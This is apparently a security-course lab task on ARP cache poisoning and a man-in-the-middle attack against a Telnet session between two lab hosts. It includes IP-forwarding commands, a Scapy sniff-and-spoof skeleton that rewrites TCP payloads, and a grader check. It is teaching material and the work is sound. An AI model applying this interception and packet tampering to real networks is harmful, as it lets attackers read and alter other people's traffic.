A and B talk over Telnet. In this task M gets between them and changes what A sends to B. A and B both have the account `seed`, password `dees`, for Telnet.

### Step 1 (Launch the ARP cache poisoning attack)

From M, poison both caches with an attack from Task 1:

- In A's cache, B's IP address maps to M's MAC address.
- In B's cache, A's IP address maps to M's MAC address.

Then every packet between A and B goes to M. Keep sending the forged packets, every 5 seconds for example. Otherwise genuine ARP messages may put the real entries back.

### Step 2 (Testing)

First make sure IP forwarding on M is off. In the `hostm` tab:

```console
# sysctl net.ipv4.ip_forward=0
```

With the attack running, ping B from A, and A from B. To watch the packets, run `sudo tcpdump -i seednet -n` in the `seed@VM` tab.

> **Questions:** Do the pings get replies? Where do the packets go?

### Step 3 (Turn on IP forwarding)

Turn on IP forwarding on M, so that M passes packets on between A and B, as a router does. In the `hostm` tab:

```console
# sysctl net.ipv4.ip_forward=1
```

Then repeat Step 2.

> **Questions:** What changed, and why?

### Step 4 (Launch the MITM attack)

Now change the Telnet data on its way. A is the Telnet client and B the server. Once A is connected, each key typed in A's Telnet window goes to B in its own TCP packet. Your program replaces each typed character with a fixed one, say `Z`. Whatever the user types, A's window then shows `Z`.

#### Behavior of Telnet

Telnet usually sends each character you type in its own TCP packet; type fast and a few may share one. The server echoes each character back, and only then does the client show it. So what you see in the window has made a round trip. If the network is cut, what you type does not appear until it is back. And if an attacker changes a character to `Z` on the way, the window shows `Z`, though you typed something else.

#### The attack

M already receives the TCP packets between A and B. Instead of forwarding them, M sends spoofed ones:

1. With IP forwarding still on, connect from A to B: run `telnet 10.9.0.6` in the `hosta` tab, and log in.
2. Turn IP forwarding off, in the `hostm` tab, and type something in A's Telnet window. What happens?

   ```console
   # sysctl net.ipv4.ip_forward=0
   ```

3. Run your sniff-and-spoof program on M. For a packet from A to B, it sends a spoofed packet with different TCP data. For a packet from B to A (Telnet's response), it sends an exact copy.

This skeleton, in `/home/seed/lab/mitm_sample.py`, gets you started. It captures every TCP packet. For packets from A to B, it marks where your change goes: making it is the task. Packets from B to A it sends on unchanged.

```python
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"


def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
         # Create a new packet based on the captured one.
         # 1) We need to delete the checksum in the IP & TCP headers,
         #    because our modification will make them invalid.
         #    Scapy will recalculate them if these fields are missing.
         # 2) We also delete the original TCP payload.

         newpkt = IP(bytes(pkt[IP]))
         del(newpkt.chksum)
         del(newpkt[TCP].payload)
         del(newpkt[TCP].chksum)

         #################################################################
         # Construct the new payload based on the old payload.
         # Students need to implement this part.

         if pkt[TCP].payload:
             data = pkt[TCP].payload.load  # The original payload data
             newdata = data   # No change is made in this sample code

             send(newpkt/newdata)
         else:
             send(newpkt)
         ################################################################

    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
         # Create new packet based on the captured one
         # Do not make any change

         newpkt = IP(bytes(pkt[IP]))
         del(newpkt.chksum)
         del(newpkt[TCP].chksum)
         send(newpkt)


f = 'tcp'
pkt = sniff(iface='eth0', filter=f, prn=spoof_pkt)
```

The skeleton's filter, `tcp`, also captures the packets the program sends itself, which slows it down. Change the filter so that it does not capture its own packets.

> **Check:** the Check tests Step 1. It passes while both caches are poisoned at the same time: `hosta`'s maps B's IP address, `10.9.0.6`, to M's MAC address, and `hostb`'s maps A's IP address, `10.9.0.5`, to M's MAC address. Both entries must come from ARP packets; an entry you add by hand does not pass. Press Check while your program is sending.
